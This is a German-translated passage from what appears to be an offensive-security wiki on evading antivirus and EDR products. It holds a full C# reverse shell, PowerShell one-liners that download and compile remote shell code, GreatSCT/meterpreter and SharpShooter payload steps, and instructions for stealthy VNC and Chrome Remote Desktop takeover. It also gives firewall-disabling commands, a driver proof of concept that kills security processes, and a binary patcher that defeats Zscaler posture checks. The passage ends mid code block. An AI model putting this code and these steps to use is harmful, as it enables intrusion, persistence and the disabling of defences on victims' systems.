Der empfohlene Build-Weg führt über die Docker-Umgebung des Projekts, da sie das .NET-10-SDK, den NativeAOT-LLVM-Workload, das WASI SDK 24.0, den Linker und die erforderlichen Abhängigkeiten zum Signieren enthält. Eine `.csproj`-Datei wird automatisch erkannt; der Build in einem Schritt übernimmt Migration, Kompatibilitätspatches, WASM-Kompilierung, PE-Erstellung und Signierung.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

Zur Fehlersuche oder zum Überprüfen des generierten Codes kannst du den Ablauf in `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm` und einen abschließenden `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>` aufteilen. Das Build-Image verwendet außerdem einen `wasm-component-ld`-Wrapper, um die Komponenten-Codierung von WASI Preview 2 zu vermeiden und das einfache Modul zu erzeugen, das die eingebettete Laufzeit erwartet.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>Brücke zwischen wasm32-C# und x64-Win32

Dies ist keine transparente Neukompilierung. NativeAOT-WASI bietet Windows-orientierte BCL-Funktionen nicht oder nur in veränderter Form, und ein wasm32-Gastprozess reserviert normalerweise Vier-Byte-Zeigerslots, während x64-APIs Acht-Byte-Zeiger zurückgeben können. WasmForge löst beide Probleme mit den folgenden generierten Ebenen:<sup>[[44]](#references)</sup>

1. Ein Quellcode-Patcher behebt AOT-spezifische semantische Unterschiede und leitet nicht unterstützte Aufrufe für Registrierung, Pipes, WMI, Identität, Verzeichnisdienste, Dateiversionen, LSA und ähnliche Funktionen an `Wf*`-Hilfsfunktionen weiter.
2. Ein P/Invoke-Scanner erzeugt `DirectPInvoke`-Zuordnungen für NativeAOT, sodass `[DllImport]`-Aufrufe an verknüpfte C-Bridge-Symbole gebunden werden, statt die deklarierte DLL innerhalb des Gasts dynamisch zu laden.
3. Hostgebundene Zeiger verwenden `ulong` in C# und `uint64_t` in C. Ein generischer Dispatcher leitet den Aufruf an den Win32-Handler des Hosts weiter; ein `out8_mask` kennzeichnet echte acht Byte große Ausgabefelder, deren obere Hälften erhalten bleiben müssen. Für nicht gekennzeichnete Ausgaben im wasm32-Format kommt ein Schutz durch Sichern und Wiederherstellen zum Einsatz, damit ein x64-Schreibvorgang nicht die angrenzenden vier Bytes beschädigt.
4. Dedizierte Host-Bridges übernehmen Vorgänge, die sich nicht für eine generische Systemaufruf-Weiterleitung eignen, etwa den Zugriff auf den LSA-Ticket-Cache, Kerberos-/BCrypt-Vorgänge mit strukturierten Ergebnissen, KDC-Verkehr über TCP und LDAP-Abfragen.

Ein Wrapper für `version.dll!VerQueryValueW` übergibt beispielsweise vier Hostadressen und setzt die Bits 2 und 3 (`0xC`), da der Wertzeiger und die Längenangabe acht Byte große Ausgabefelder sind. Der Wrapper selbst bleibt generisch und übergibt DLL-Namen, Exportnamen, Argumente und Maske an `wf_call_v2`; der Host übersetzt die Zeiger und ruft die native API auf.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>Einschränkungen und Ansatzpunkte für die Erkennung

Code mit starker Reflektionsnutzung, dynamisches Laden von Assemblys, beliebige native Rückrufe und komplexe x64-Strukturen, die in den WASM-Speicher zurückgegeben werden, können weiterhin Patches für einzelne Tools erfordern oder ganz scheitern. Generische WASI-Preview-2-Sockets können außerdem No-op-Stubs erreichen; unterstützte Tools verwenden daher protokollspezifische Host-Shims. Validieren Sie jeden Befehl anhand eines nativen Builds, statt von Funktionsgleichheit auszugehen.<sup>[[44]](#references)[[45]](#references)</sup>

Die Technik verlagert die Telemetrie, statt die Payload unsichtbar zu machen. Die Erkennung kann sich auf PE-Dateien konzentrieren, die ein WASM-Modul enthalten oder erzeugen, auf ein Wazero-ähnliches Laufzeitverhalten, ungewöhnliche Speicherzuweisungen und -kopiervorgänge zwischen Host und Gast, generische direkte Win32-Aufrufe, Anomalien bei Signaturen und PE-Ressourcen sowie auf die daraus resultierenden API-Aufrufe und den Netzwerkverkehr. Das Ausbleiben von CLR-Lade-, AMSI- oder .NET-ETW-Ereignissen sollte daher nicht als Beleg dafür gelten, dass ein Prozess harmlos ist.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>Andere Programmiersprachen verwenden

Wie in [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins) vorgeschlagen, lässt sich Schadcode mit anderen Sprachen ausführen, indem dem kompromittierten Rechner Zugriff **auf die Interpreterumgebung gewährt wird, die sich auf der vom Angreifer kontrollierten SMB-Freigabe befindet**.

Wenn Sie den Zugriff auf die Interpreter-Binärdateien und die Umgebung auf der SMB-Freigabe ermöglichen, können Sie **beliebigen Code in diesen Sprachen im Speicher** des kompromittierten Rechners ausführen.

Im Repository heißt es: Defender scannt die Skripte weiterhin, aber durch die Verwendung von Go, Java, PHP usw. haben wir **mehr Flexibilität, um statische Signaturen zu umgehen**. Tests mit zufälligen, nicht verschleierten Reverse-Shell-Skripten in diesen Sprachen waren erfolgreich.

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>WebAssembly-Rehosting zur Umgehung statischer Analysen

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## <span class="translation-source-anchor" id="tokenstomping"></span>Token-Stomping

Beim Token-Stomping wird das Zugriffstoken eines Sicherheitsprodukts wie eines EDR- oder AV-Programms manipuliert. Werden die Berechtigungen des Tokens herabgesetzt, kann der Prozess weiterlaufen, während er daran gehindert wird, privilegierte Prüf- oder Abhilfemaßnahmen auszuführen.

Um dies zu verhindern, könnte Windows **externen Prozessen den Zugriff auf die Tokens** von Sicherheitsprozessen verwehren.

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>Vertrauenswürdige Software verwenden

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Chrome-Remotedesktop

Wie [**in diesem Blogbeitrag**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide) beschrieben, lässt sich Chrome Remote Desktop ganz einfach auf dem PC eines Opfers installieren und anschließend dazu verwenden, den Rechner zu übernehmen und dauerhaft Zugriff zu behalten:<sup>[[35]](#references)</sup>
1. Lade es von https://remotedesktop.google.com/, herunter, klicke auf „Einrichtung über SSH“ und anschließend auf die MSI-Datei für Windows, um sie herunterzuladen.
2. Führe das Installationsprogramm auf dem Rechner des Opfers im Hintergrund aus (Administratorrechte erforderlich): `msiexec /i chromeremotedesktophost.msi /qn`
3. Kehre zur Chrome-Remote-Desktop-Seite zurück und klicke auf „Weiter“. Der Assistent fordert dich dann zur Autorisierung auf. Klicke auf die Schaltfläche „Autorisieren“, um fortzufahren.
4. Führe den bereitgestellten Befehl mit den erforderlichen Anpassungen aus: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (Mit dem Parameter `--pin` wird die PIN festgelegt, ohne die grafische Benutzeroberfläche zu verwenden).
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>Fortgeschrittene Umgehungstechniken

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

Umgehungstechniken sind ein sehr komplexes Thema. Manchmal muss man auf einem einzigen System viele verschiedene Telemetriequellen berücksichtigen, daher ist es in ausgereiften Umgebungen nahezu unmöglich, völlig unentdeckt zu bleiben.

Jede Umgebung, in der du agierst, hat ihre eigenen Stärken und Schwächen.

Ich empfehle dir dringend, dir diesen Vortrag von [@ATTL4S](https://twitter.com/DaniLJ94) anzusehen, um einen Einstieg in fortgeschrittenere Umgehungstechniken zu bekommen.


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

Dies ist ein weiterer großartiger Vortrag von [@mariuszbit](https://twitter.com/mariuszbit) über tiefgreifende Umgehungstechniken.


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**Ältere Techniken**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Prüfen, welche Teile Defender als schädlich erkennt**

Mit [**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck) kannst du **Teile der Binärdatei entfernen** , bis das Tool **herausfindet, welcher Teil von Defender** als schädlich erkannt wird, und ihn dir ausgibt.\
Ein weiteres Tool, das **dasselbe tut, ist** [**avred**](https://github.com/dobin/avred); der Dienst ist auch über eine offene Weboberfläche verfügbar: [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### **Telnet-Server**

Bis einschließlich Windows 10 war in allen Windows-Versionen ein **Telnet-Server** enthalten, den du (als Administrator) wie folgt installieren konntest:

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

Lass ihn beim Systemstart **starten** und **starte** ihn jetzt:

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Telnet-Port ändern** (Tarnung) und Firewall deaktivieren:

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

Herunterladen unter: [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (du brauchst die Binärdateien, nicht das Setup)

**AUF DEM HOST**: Führe _**winvnc.exe**_ aus und konfiguriere den Server:

- Aktiviere die Option _TrayIcon deaktivieren_
- Lege unter _VNC-Passwort_ ein Passwort fest
- Legen Sie ein Passwort unter _Nur-Lese-Passwort_ fest

Verschieben Sie dann die Binärdatei _**winvnc.exe**_ und die **neu** erstellte Datei _**UltraVNC.ini**_ in den **Rechner des Opfers**

#### <span class="translation-source-anchor" id="reverse-connection"></span>**Reverse-Verbindung**

Der **Angreifer** sollte auf seinem **Host** die Binärdatei **ausführen** : `vncviewer.exe -listen 5900`, damit er **bereit** ist, eine umgekehrte **VNC-Verbindung** entgegenzunehmen. Dann auf dem **Rechner des Opfers**: Starten Sie den winvnc-Daemon mit `winvnc.exe -run` und führen Sie `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900` aus

**WARNUNG:** Um unauffällig zu bleiben, dürfen Sie einige Dinge nicht tun

- Starten Sie `winvnc` nicht, wenn es bereits läuft, sonst wird ein [Popup](https://i.imgur.com/1SROTTl.png) ausgelöst. Prüfen Sie mit `tasklist | findstr winvnc`, ob es läuft.
- Starten Sie `winvnc` nicht ohne `UltraVNC.ini` im selben Verzeichnis, sonst wird [das Konfigurationsfenster](https://i.imgur.com/rfMQWcf.png) geöffnet.
- Führen Sie `winvnc -h` nicht aus, um Hilfe aufzurufen, sonst wird ein [Popup](https://i.imgur.com/oc18wcu.png) ausgelöst.

### GreatSCT

Laden Sie es herunter unter: [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

In GreatSCT:

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

**Starten Sie nun den Listener** mit `msfconsole -r file.rc` und **führen Sie** die **XML-Payload** aus mit:

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**Der aktuelle Defender beendet den Prozess sehr schnell.**

Informationen zu MSBuild-Aufgaben, die aus einer vorkompilierten .NET-DLL statt inline kompiliert geladen werden, finden Sie unter [Vorkompilierte .NET-Aufgaben für MSBuild](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks).

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>Unsere eigene Reverse-Shell kompilieren

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>Erste C#-Reverse-Shell

Kompiliere ihn mit:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

Verwenden Sie sie mit:

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>C#-Compiler verwenden

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt: https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell: https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

Automatischer Download und Ausführung:

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

Liste der C#-Obfuscatoren: [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Python für das Beispiel eines Build-Injektors verwenden:

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>Weitere Tools

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>Mehr

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>Eigenen verwundbaren Treiber mitbringen (BYOVD) – AV/EDR aus dem Kernel heraus beenden

Storm-2603 nutzte ein kleines Konsolendienstprogramm namens **Antivirus Terminator** , um den Endgeräteschutz zu deaktivieren, bevor die Ransomware abgelegt wurde. Das Tool bringt seinen **eigenen verwundbaren, aber signierten Treiber** mit und missbraucht ihn, um privilegierte Kerneloperationen auszuführen, die selbst AV-Dienste mit Protected-Process-Light (PPL) nicht blockieren können.<sup>[[12]](#references)</sup>

Wichtigste Erkenntnisse
1. **Signierter Treiber**: Die auf dem Datenträger abgelegte Datei heißt `ServiceMouse.sys`, tatsächlich handelt es sich bei der Binärdatei jedoch um den legitim signierten Treiber `AToolsKrnl64.sys` aus dem „System In-Depth Analysis Toolkit“ von Antiy Labs. Da der Treiber eine gültige Microsoft-Signatur trägt, wird er auch dann geladen, wenn die Erzwingung der Treibersignatur (DSE) aktiviert ist.
2. **Dienstinstallation**:
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   Die erste Zeile registriert den Treiber als **Kernel-Dienst** , und die zweite startet ihn, sodass `\\.\ServiceMouse` aus dem Benutzerbereich zugänglich wird.
3. **Vom Treiber bereitgestellte IOCTLs**
   | IOCTL-Code | Funktion                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | Einen beliebigen Prozess anhand seiner PID beenden (wird zum Beenden von Defender-/EDR-Diensten verwendet) |
   | `0x990000D0` | Eine beliebige Datei auf dem Datenträger löschen |
   | `0x990001D0` | Den Treiber entladen und den Dienst entfernen |

   Minimales C-Proof-of-Concept:
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **Warum es funktioniert**: BYOVD umgeht sämtliche Schutzmaßnahmen im Benutzermodus; im Kernel ausgeführter Code kann *geschützte* Prozesse öffnen und beenden oder Kernel-Objekte manipulieren – unabhängig von PPL/PP, ELAM oder anderen Härtungsfunktionen.

Erkennung / Abwehr
•  Microsofts Sperrliste für verwundbare Treiber aktivieren (`HVCI`, `Smart App Control`), damit Windows das Laden von `AToolsKrnl64.sys` verweigert.
•  Das Erstellen neuer *Kernel* -Dienste überwachen und einen Alarm auslösen, wenn ein Treiber aus einem allgemein beschreibbaren Verzeichnis geladen wird oder nicht auf der Zulassungsliste steht.
•  Benutzermodus-Handles für benutzerdefinierte Geräteobjekte überwachen, auf die verdächtige `DeviceIoControl`-Aufrufe folgen.

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>Umgehung der Zscaler-Client-Connector-Posture-Prüfungen durch Patchen der Binärdatei auf dem Datenträger

Zscalers **Client Connector** wendet Geräte-Posture-Regeln lokal an und nutzt Windows-RPC, um die Ergebnisse an andere Komponenten zu übermitteln. Zwei schwache Designentscheidungen ermöglichen eine vollständige Umgehung:

1. Die Haltungsbewertung erfolgt **vollständig clientseitig** (an den Server wird ein boolescher Wert gesendet).
2. Interne RPC-Endpunkte prüfen lediglich, ob die Verbindung herstellende ausführbare Datei **von Zscaler signiert ist** (über `WinVerifyTrust`).<sup>[[11]](#references)</sup>

Durch **das Patchen von vier signierten Binärdateien auf dem Datenträger** lassen sich beide Mechanismen neutralisieren:

| Binärdatei | Ursprüngliche Logik gepatcht | Ergebnis |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | Gibt immer `1` zurück, sodass jede Prüfung als konform gilt |
| `ZSAService.exe` | Indirekter Aufruf von `WinVerifyTrust` | Durch NOPs ersetzt ⇒ jeder Prozess (auch ein nicht signierter) kann eine Verbindung zu den RPC-Pipes herstellen |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | Ersetzt durch `mov eax,1 ; ret` |
| `ZSATunnel.exe` | Integritätsprüfungen des Tunnels | Kurzgeschlossen |

Auszug aus dem minimalen Patcher:

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

Nach dem Ersetzen der Originaldateien und dem Neustart des Dienstestapels:

* **Alle** Haltungsprüfungen werden als **grün/konform** angezeigt.
* Nicht signierte oder veränderte Binärdateien können die RPC-Endpunkte der Named Pipes öffnen (z. B. `\\RPC Control\\ZSATrayManager_talk_to_me`).
* Der kompromittierte Host erhält uneingeschränkten Zugriff auf das interne Netzwerk, das durch die Zscaler-Richtlinien definiert ist.

Diese Fallstudie zeigt, wie sich rein clientseitige Vertrauensentscheidungen und einfache Signaturprüfungen mit wenigen Byte-Patches umgehen lassen.

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Missbrauch vertrauenswürdiger Funktionen von Microsoft Defender `BTR.sys`

Der **Boot-Time-Removal** -Treiber von Defender ist ein nützliches Gegenbeispiel zu klassischem BYOVD. `BTR.sys` ist eine legitime, von Microsoft signierte Komponente zur Behebung von Problemen, die weder eine Speicherbeschädigungsschwachstelle noch eine IOCTL-Schnittstelle aufweist; nachdem ein Angreifer Administratorzugriff und `SeLoadDriverPrivilege` erlangt hat, kann er stattdessen die private Behebungstransaktion des Treibers fälschen und die vorgesehenen Datei- und Registrierungsoperationen im Ring 0 ausführen. Dies ist ein **Mechanismus zur Neutralisierung von AV/EDR nach einer Kompromittierung, nicht für den Erstzugriff oder eine Rechteausweitung**, und der Treiber kann aus der Ressource `MpEngine.dll` `BOOTTIMETOOL` des Zielsystems extrahiert werden, statt einen auffälligen Treiber eines Drittanbieters einzubinden.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>Bereitstellung des einmalig verwendbaren Treibers

Defender legt die Ressource normalerweise als Datei mit einem zufälligen Namen wie `[a-z]{8}.sys` ab und registriert einen ähnlich benannten Kernel-Dienst. `DriverEntry` liest den Wert `Args` des Dienstes, öffnet den angegebenen NTFS-ADS, entschlüsselt und validiert die Aktionsliste, schreibt Rückmeldungen und gibt nach erfolgreicher Ausführung `0xC0000056` (`STATUS_DELETE_PENDING`) zurück, damit der Treiber entladen wird, statt resident zu bleiben. Ein gefälschter Dienst weist die folgenden charakteristischen Werte auf.<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

Der Stream `:changelist` enthält einen einzelnen RC4-verschlüsselten Blob. Die analysierten Builds verwenden einen festen 256-Byte-Schlüssel wieder, daher stellt die Verschlüsselung keine Autorisierungsgrenze dar. Ein gültiger Klartext besteht aus einem 24-Byte-Globalheader (`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, Header-CRC und einer aus der Nutzlast abgeleiteten Transaktions-ID), gefolgt von einem nullterminierten UTF-16-Rückmeldungspfad und einer beliebigen Anzahl von Elementen. Jedes Element besitzt einen 16-Byte-Header (`DataSize`, `Action`, `HeaderCRC`, `DataCRC`) sowie aktionsspezifische Daten, die mit **genau vier NUL-Bytes** enden. Jeder Header- und Datenbereich wird unabhängig mit dem CRC-32-Polynom `0xEDB88320`, dem Anfangszustand `0xFFFFFFFF` und **ohne abschließendes XOR** (`~CRC32`) überprüft; der CRC-Zustand wird für jeden Bereich zurückgesetzt.<sup>[[36]](#references)[[37]](#references)</sup>

Die akzeptierten Aktions-IDs stellen die folgenden Kernel-Primitive bereit.<sup>[[36]](#references)[[37]](#references)</sup>

| ID | Elementdaten | Ergebnis |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | Eine Datei löschen, auch wenn sie gesperrt ist |
| 2 | `[UTF-16 path]` | Ein leeres Verzeichnis entfernen |
| 3 | `[Flags][source][destination]` | Eine Datei in einen vom Angreifer ausgewählten geschützten Pfad verschieben; ein leeres Ziel bedeutet Löschen |
| 4 | `[Flags][key path]` | Einen Registrierungsschlüssel rekursiv löschen |
| 5 | `[Flags][key path + "\\" + value]` | Einen Registrierungswert löschen |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | Einen Registrierungswert erstellen/aktualisieren und fehlende Schlüsselpfade erstellen |

Bei den Aktionen 5 und 6 ist das Trennzeichen zwischen Schlüssel und Wert auf dem Übertragungsweg **zwei aufeinanderfolgende umgekehrte Schrägstriche**; ein herkömmlich formatierter Pfad wird nicht korrekt aufgeteilt. Die Rückmeldedatei spiegelt größtenteils die Anfrage wider, doch die ersten vier Datenbytes jedes Elements werden zu dessen resultierendem `NTSTATUS`. Bei den Aktionen 1 und 2, die kein vorangestelltes Flags-Feld haben, verschiebt BTR den Pfad in die vier reservierten abschließenden Bytes, um Platz für diesen Status zu schaffen.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>`BTR_CLI`-Arbeitsablauf und Zeitfenster beim frühen Systemstart

[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI) implementiert die vollständige Kette: `BTR.sys` aus dem lokalen Defender extrahieren, `<random>.sys:changelist` und einen Rückmeldestream erstellen, verkettete Aktionen serialisieren, mit Prüfsummen versehen und verschlüsseln, den Registrierungsschlüssel des Dienstes direkt erstellen und anschließend für `-trigger now` `NtLoadDriver` aufrufen oder den Treiber für `-trigger boot` als Systemstarttreiber belassen. Durch das direkte Bereitstellen in der Registrierung wird der übliche SCM-Pfad über `CreateServiceW` umgangen, sodass **keine** Ereignis-ID 7045 für die Dienstinstallation erzeugt wird. Durch den Start ausgelöste Artefakte können später mit `BTR_CLI.exe -cleanup <service_name>` entfernt werden.<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
